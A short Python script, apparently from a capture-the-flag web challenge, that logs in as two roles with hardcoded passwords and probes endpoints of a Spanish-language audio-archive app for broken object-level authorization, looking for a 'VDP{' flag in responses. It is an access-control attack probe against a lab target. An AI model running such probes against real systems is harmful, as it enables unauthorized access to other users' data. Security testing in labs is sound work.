import sys; sys.path.insert(0,".")
import explore as E

def run(tag,user,pw,paths):
    op,jar=E.mkopener()
    E.login(op,user,pw)
    for method,p in paths:
        st,hd,body,url=E.req(op,method,p)
        snippet=b""
        if b"VDP{" in body: snippet=b" FLAG-PRESENT"
        import re
        m=re.search(rb'data-ajena|no consulta esta sala|todav|cerrad|vencid|Abierta con', body, re.I)
        tok=(b" ["+m.group(0)+b"]") if m else b""
        print(f"[{tag}] {method} {p} -> {st} len={len(body)} ct={hd.get('Content-Type','')[:25]}{snippet.decode()}{tok.decode(errors='replace')}")

# BOLA via GET: oyente trying to read the reserved pieza directly
run("oyente","oyente","Marimba-Al-Alba-2027",[
    ("GET","/salas/reservada/piezas/RV-003"),
    ("GET","/salas/reservada/piezas"),
    ("GET","/salas/litoral/piezas"),
])
# curaduria listing + method probe (GET on POST route)
run("curaduria","curaduria","Cinta-Magnetica-2027",[
    ("GET","/salas/reservada/piezas"),
    ("GET","/escucha/nueva"),
])
